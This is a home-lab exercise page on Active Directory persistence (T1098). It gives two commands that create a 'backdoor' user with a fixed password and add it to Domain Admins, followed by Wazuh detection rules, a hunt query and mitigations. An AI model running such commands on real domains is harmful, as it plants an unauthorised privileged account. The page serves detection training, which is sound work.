# AD persistence: adding a user to Domain Admins

| | |
|---|---|
| **Tactic** | Persistence / Privilege Escalation |
| **Technique** | T1098 Account Manipulation |
| **Attacker** | Parrot OS (10.10.10.5) |

> ⚠️ Lab only. Run this exclusively against the isolated lab network described in [01-architecture](../docs/01-architecture.md).

## Objective
Simulate an attacker with admin rights creating a backdoor domain admin, and detect it with rule 100220.

## Attack
```powershell
# On win-dc01 (or remotely with RSAT)
net user backdoor P@ssw0rd123! /add /domain
net group "Domain Admins" backdoor /add /domain
```

## Expected detection
| Rule | Expected |
|---|---|
| Default Windows ruleset | User account created (event 4720); note the exact rule ID that fires |
| **100220** | Member added to *Domain Admins* (event 4728), level 13 |

## Hunt
```
data.win.system.eventID:(4720 or 4728) and agent.name:win-dc01
```

## Mitigation
- Tiered admin model, PIM/just-in-time admin, alert on every privileged group change.
- Review privileged group membership regularly. This links to my [shadow-access-hunter](https://github.com/mr3ddy94/shadow-access-hunter) project for the Entra ID side.

## My results  <!-- fill in after running the exercise -->

- **Date run:**
- **Detected?** ☐ Yes ☐ Partially ☐ No
- **Rule IDs that fired:**
- **Time from attack to alert:**
- **Screenshots:** `evidence/06-ad-privilege-persistence/` (attack terminal, Wazuh alert, alert JSON)
- **What I learned / what I'd tune:**
